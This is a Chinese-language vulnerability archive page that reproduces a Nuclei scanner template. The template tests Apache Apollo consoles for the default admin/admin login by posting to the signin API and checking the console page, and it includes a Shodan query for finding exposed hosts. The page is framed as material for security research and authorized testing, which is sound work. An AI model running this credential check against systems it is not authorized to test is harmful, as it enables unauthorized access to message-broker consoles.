---
title: 'apache-apollo-default-login: Apache Apollo - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Apollo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-apollo-default-login.yaml
biupoc_url: https://poc.biu.life/ti/8dv9NCHJViC6hCfCHRj9276MZUd8ZEDG4udNhjMnhLwXA5zDjpYA7SUp4k-QPUp4ikwoPMSIzPSWKI7IWF_iXNd1ecY5
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_apollo_default_login/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://activemq.apache.org/components/classic/documentation/user-manual
- https://blog.christianposta.com/apollo/introducing-apache-apollo-part-i/
- https://activemq.apache.org/components/classic/documentation/mqtt-manual
- https://nuclei-templates.com/vulnerability/dast/
---

# apache-apollo-default-login: Apache Apollo - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8dv9NCHJViC6hCfCHRj9276MZUd8ZEDG4udNhjMnhLwXA5zDjpYA7SUp4k-QPUp4ikwoPMSIzPSWKI7IWF_iXNd1ecY5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Apollo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: apache-apollo-default-login

info:
  name: Apache Apollo - Default Login
  author: ritikchaddha
  severity: high
  classification:
    cpe: cpe:2.3:a:apache:activemq_apollo:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: apache
    product: activemq_apollo
    shodan-query: title:"Apache Apollo"
  tags: apache,apollo,default-login,misconfig,vuln
variables:
  username: 'admin'
  password: 'admin'

http:
  - raw:
      - |
        POST /api/json/session/signin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        username={{username}}&password={{password}}
      - |
        GET /console/index.html HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        part: body_1
        regex:
          - '^\s*true\s*$'

      - type: word
        part: body_2
        words:
          - '<strong>Log Details:'
          - 'Store Status'
          - 'Logout</a>'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100db819a177c16db07e25fc3f5762ce9dfa4c60e3a7029735f40e5f68ccb1c032502206d0d6b689d6136401372180aa94f09bbcd7cd275207a8d2a369bb5cbd9134849:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-apollo-default-login-apache-apollo-default-login.yaml`](../../pocs/2025/2025_apache-apollo-default-login-apache-apollo-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-apollo-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_apollo_default_login/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://activemq.apache.org/components/classic/documentation/user-manual
- https://blog.christianposta.com/apollo/introducing-apache-apollo-part-i/
- https://activemq.apache.org/components/classic/documentation/mqtt-manual
- https://nuclei-templates.com/vulnerability/dast/
